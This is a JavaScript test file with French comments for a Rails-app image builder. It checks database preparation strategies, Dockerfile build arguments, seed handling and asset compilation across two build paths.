test("database_prepare: migrate rejoue tout l'historique, sans repli silencieux", () => {
  const prepare = dbPrepareCommand({ strategy: "migrate", schemaFile: "db/schema.rb" });

  assert.equal(prepare.strategy, "migrate");
  assert.equal(prepare.command, DB_PREPARE_MIGRATE);
  assert.doesNotMatch(prepare.command, /db:schema:load/, "un choix explicite est respecté");
  // Aucun « || » : un choix explicite doit échouer bruyamment, pas se faire
  // rattraper par un chargement de schéma qui remettrait la table à vide.
  assert.ok(!prepare.command.includes("||"));
});

test("un schéma secondaire manquant fait basculer sur les migrations, EN LE DISANT", () => {
  // Sans cette bascule, `db:schema:load` s'arrête sur « db/cache_schema.rb
  // doesn't exist yet » — la construction échoue sur une application saine,
  // dont les migrations créent justement cette base. Rails conseille
  // lui-même db:migrate dans ce cas.
  const prepare = dbPrepareCommand({
    schemaFile: "db/schema.rb",
    schemasManquants: ["db/cache_schema.rb", "db/cable_schema.rb"],
  });

  assert.equal(prepare.strategy, "migrate");
  assert.equal(prepare.command, DB_PREPARE_MIGRATE);
  assert.doesNotMatch(prepare.command, /db:schema:load/);
  assert.equal(prepare.findings.length, 1);
  assert.equal(prepare.findings[0].code, "prepare-schemas-incomplets");
  // Le diagnostic doit NOMMER les fichiers : « plusieurs bases » sans les
  // nommer laisserait le mainteneur chercher lequel manque.
  assert.match(prepare.findings[0].message, /db\/cache_schema\.rb/);
  assert.match(prepare.findings[0].message, /db\/cable_schema\.rb/);
});

test("des schémas secondaires tous présents laissent le chargement du schéma", () => {
  for (const schemasManquants of [[], undefined]) {
    const prepare = dbPrepareCommand({ schemaFile: "db/schema.rb", schemasManquants });

    assert.equal(prepare.strategy, "schema", String(schemasManquants));
    assert.equal(prepare.command, DB_PREPARE_SCHEMA);
    assert.deepEqual(prepare.findings, []);
  }
});

test("le relevé de schémas manquants ne sème pas davantage", () => {
  // L'invariant du huitième commit vaut pour TOUTES les branches, celle-ci
  // comprise : la préparation ne charge jamais db/seeds.rb.
  const { command } = dbPrepareCommand({
    schemaFile: "db/schema.rb",
    schemasManquants: ["db/cache_schema.rb"],
  });

  assert.doesNotMatch(command, /db:seed/);
  assert.doesNotMatch(command, /db:prepare/);
});

test("le RÉSUMÉ et la COMMANDE ne peuvent pas diverger", () => {
  // Deux endroits décident du même fait : dbPrepareCommand fabrique la
  // commande, describeDatabasePrepare la raconte. Rien dans le langage ne les
  // relie — ce test est le lien. Un résumé annonçant « chargement de
  // db/schema.rb » pendant que la construction rejoue les migrations enverrait
  // le mainteneur chercher une panne au mauvais endroit.
  const manifestes = [
    { schemaFile: "db/schema.rb" },
    { schemaFile: "db/structure.sql" },
    { schemaFile: null },
    { schemaFile: undefined },
    { schemaFile: "db/schema.rb", schemasManquants: [] },
    { schemaFile: "db/schema.rb", schemasManquants: ["db/cache_schema.rb"] },
    { schemaFile: "db/structure.sql", schemasManquants: ["db/cache_structure.sql"] },
    { schemaFile: "db/schema.rb", databasePrepare: "migrate" },
    { schemaFile: null, databasePrepare: "migrate" },
    { schemaFile: "db/schema.rb", dataMigrations: ["20260514210000_create_currencies.rb"] },
  ];

  for (const manifest of manifestes) {
    const { strategy, command } = dbPrepareCommand({
      strategy: manifest.databasePrepare,
      schemaFile: manifest.schemaFile,
      schemasManquants: manifest.schemasManquants,
    });
    const ligne = formatReport({ manifest })
      .split("\n")
      .find((l) => l.startsWith("Préparation base"));
    const trace = `${JSON.stringify(manifest)} → ${ligne}`;

    if (strategy === "migrate") {
      assert.match(ligne, /rejeu des migrations/, trace);
      assert.doesNotMatch(ligne, /chargement de/, trace);
      // La réserve sur les migrations porteuses n'a plus lieu d'être : elles
      // tournent.
      assert.doesNotMatch(ligne, /ne seront donc pas insérées/, trace);
    } else {
      assert.match(ligne, /chargement de/, trace);
      assert.match(ligne, /db:schema:load/, trace);
      assert.equal(command, DB_PREPARE_SCHEMA, trace);
      // Le résumé doit nommer le fichier RÉELLEMENT chargé, pas db/schema.rb
      // par habitude : structure.sql se lit autrement.
      assert.ok(ligne.includes(manifest.schemaFile), trace);
    }
  }
});

test("LES DEUX CHEMINS DE CONSTRUCTION portent le même défaut de préparation", () => {
  // railsbox construit de deux façons : monolithique (build.sh + Dockerfile) et
  // découplée (build-app-disk.sh + base/app.Dockerfile), cette dernière étant
  // celle que la chaîne PUBLIQUE emploie. Le défaut du second était resté à
  // `db:prepare` quand le premier a cessé de semer — invisible, parce que
  // l'argument est toujours passé explicitement. Un défaut n'a pas le droit de
  // contredire l'invariant qu'il est censé porter.
  const dockerfiles = [
    "tools/build-v86-image/Dockerfile",
    "tools/build-v86-image/base/app.Dockerfile",
  ];

  for (const chemin of dockerfiles) {
    const defaut = /^ARG DB_PREPARE_COMMAND="([^"]*)"/m.exec(readFileSync(chemin, "utf8"));

    assert.ok(defaut, `${chemin} doit déclarer ARG DB_PREPARE_COMMAND`);
    assert.equal(defaut[1], DB_PREPARE_SCHEMA, chemin);
    assert.doesNotMatch(defaut[1], /db:prepare/, `${chemin} ne doit plus préparer-et-semer`);
    assert.doesNotMatch(defaut[1], /db:seed/, `${chemin} ne doit pas semer`);
  }
});

test("TOUT étage qui compile des gems accepte EXTRA_PACKAGES, et on le lui passe", () => {
  // Deuxième divergence du même genre : les en-têtes déduits du Gemfile.lock
  // n'arrivaient qu'au disque i386. Or `bundle install` tourne AUSSI à l'étage
  // amd64 de précompilation, et une gem sans variante binaire y compile —
  // webp-ffi y a fait échouer la construction découplée, celle de la chaîne
  // publique, alors que la monolithique passait.
  const etages = [
    "tools/build-v86-image/Dockerfile",
    "tools/build-v86-image/assets-amd64.Dockerfile",
  ];
  for (const chemin of etages) {
    const texte = readFileSync(chemin, "utf8");

    assert.match(texte, /^ARG EXTRA_PACKAGES=/m, `${chemin} doit déclarer l'ARG`);
    assert.match(texte, /\$\{?EXTRA_PACKAGES\}?/, `${chemin} doit s'en servir`);
  }

  // Déclarer l'ARG ne suffit pas : sans --build-arg, il reste vide et le
  // symptôme est le même. Les deux scripts de construction doivent le passer.
  for (const chemin of [
    "tools/build-v86-image/build.sh",
    "tools/build-v86-image/build-app-disk.sh",
  ]) {
    assert.match(
      readFileSync(chemin, "utf8"),
      /--build-arg "EXTRA_PACKAGES=/,
      `${chemin} doit transmettre EXTRA_PACKAGES`,
    );
  }

  const decouple = readFileSync("tools/build-v86-image/build-app-disk.sh", "utf8");
  assert.match(decouple, /case "\$paquet" in nodejs\|npm\) continue/);
  assert.match(decouple, /--build-arg "EXTRA_PACKAGES=\$ASSET_EXTRA_PACKAGES"/);
  assert.match(decouple, /--build-arg "BUILD_ONLY_SYSTEM_PACKAGES=/);

  const appDockerfile = readFileSync("tools/build-v86-image/base/app.Dockerfile", "utf8");
  assert.match(appDockerfile, /ARG BUILD_ONLY_SYSTEM_PACKAGES=""/);
  assert.match(appDockerfile, /apt-get purge -y --auto-remove -- \$\{BUILD_ONLY_SYSTEM_PACKAGES\}/);
});

test("les bundles fondés sur un gemspec reçoivent leurs métadonnées avant l'installation", () => {
  for (const path of [
    "tools/build-v86-image/Dockerfile",
    "tools/build-v86-image/base/app.Dockerfile",
  ]) {
    const dockerfile = readFileSync(path, "utf8");
    assert.match(dockerfile, /--mount=type=bind,source=\.,target=\/rib-source,ro/, path);
    assert.match(dockerfile, /\/rib-source\/\*\.gemspec/, path);
    assert.match(dockerfile, /cp -a \/rib-source\/lib/, path);
  }
});

test("les étages de bundle créent un database.yml jetable quand le dépôt n'en fournit pas", () => {
  for (const chemin of [
    "tools/build-v86-image/Dockerfile",
    "tools/build-v86-image/assets-amd64.Dockerfile",
    "tools/build-v86-image/base/app.Dockerfile",
  ]) {
    const dockerfile = readFileSync(chemin, "utf8");
    assert.match(dockerfile, /! -f \/rib-source\/config\/database\.yml/, chemin);
    assert.match(dockerfile, /adapter: %s/, chemin);
  }
  const script = readFileSync("tools/build-v86-image/build-app-disk.sh", "utf8");
  assert.match(script, /--build-arg "DATABASE=\$DATABASE"/);
});

test("la construction découplée accepte des variables explicites sans eval", () => {
  const script = readFileSync("tools/build-v86-image/build-app-disk.sh", "utf8");
  assert.match(script, /--env\)\s+paire_env=/);
  assert.match(script, /--env attend NOM=VALEUR/);
  assert.match(script, /APP_ENV_MANIFEST="\$\{APP_ENV_MANIFEST:-\}\$\{APP_ENV_OVERRIDES\}"/);
  assert.doesNotMatch(script, /eval[^\n]*APP_ENV_OVERRIDES/);
});

test("les copies de build neutralisent les shebangs CRLF sans toucher au dépôt", () => {
  for (const path of [
    "tools/build-v86-image/assets-amd64.Dockerfile",
    "tools/build-v86-image/base/app.Dockerfile",
    "tools/build-v86-image/Dockerfile",
  ]) {
    const dockerfile = readFileSync(path, "utf8");
    assert.match(dockerfile, /case "\$first" in "#!"\*"\$cr"\)/, path);
    assert.match(dockerfile, /sed -i "1s\/\\r\$\/\/"/, path);
  }
});

test("la récolte d'assets ignore les fichiers modifiés à la racine", () => {
  const dockerfile = readFileSync("tools/build-v86-image/assets-amd64.Dockerfile", "utf8");
  assert.match(dockerfile, /if \(\$0 == "\."\) next/);
});

test("les deux étages d'assets conservent la trace complète des erreurs", () => {
  for (const chemin of [
    "tools/build-v86-image/assets-amd64.Dockerfile",
    "tools/build-v86-image/base/app.Dockerfile",
  ]) {
    assert.match(readFileSync(chemin, "utf8"), /rails assets:precompile --trace/);
  }
});

test("l'étage amd64 impose Node à ExecJS malgré le substitut Bun", () => {
  const dockerfile = readFileSync("tools/build-v86-image/assets-amd64.Dockerfile", "utf8");

  assert.match(dockerfile, /EXECJS_RUNTIME=Node/);
});

test("une valeur non reconnue retombe sur le chargement du schéma", () => {
  for (const strategy of ["auto", "", null, undefined, "Migrate"]) {
    assert.equal(
      dbPrepareCommand({ strategy, schemaFile: "db/schema.rb" }).command,
      DB_PREPARE_SCHEMA,
      String(strategy),
    );
  }
});

test("les seeds n'ont qu'UN seul endroit, y compris quand la commande est personnalisée", () => {
  // La régression que l'invariant existe pour empêcher : une commande de seed
  // déclarée dans railsbox.yml ne doit pas être doublée par la préparation.
  const args = buildArgs({
    manifest: {
      ruby: "3.3.12",
      database: "sqlite3",
      services: {},
      schemaFile: "db/schema.rb",
      seed: { command: "bin/rails runner db/seeds/demo.rb" },
    },
    specs: new Map(),
    hasSeeds: true,
    appName: "demo",
  });

  assert.equal(args.SEED_COMMAND, "bin/rails runner db/seeds/demo.rb");
  assert.doesNotMatch(args.DB_PREPARE_COMMAND, /seed/, "la préparation ne sème pas");
  assert.match(args.DB_PREPARE_COMMAND, /db:schema:load/);
});

test("la clé railsbox.yml pilote bien DB_PREPARE_COMMAND de bout en bout", async () => {
  const dir = await createApp({
    Gemfile: 'gem "rails"\n',
    "Gemfile.lock": SQLITE_LOCK,
    ".ruby-version": "3.3.12\n",
    "config/database.yml": "production:\n  adapter: sqlite3\n",
    "db/migrate/20260514210000_create_currencies.rb":
      "def up\n  execute \"INSERT INTO currencies (code) VALUES ('XAF')\"\nend\n",
    "railsbox.yml": "database_prepare: migrate\n",
  });
  const analysis = await analyzeApp(dir, "demo");
  assert.equal(analysis.args.DB_PREPARE_COMMAND, DB_PREPARE_MIGRATE);
  assert.equal(analysis.args.DB_PREPARE_STRATEGY, "migrate");
  assert.deepEqual(analysis.manifest.dataMigrations, ["20260514210000_create_currencies.rb"]);
});
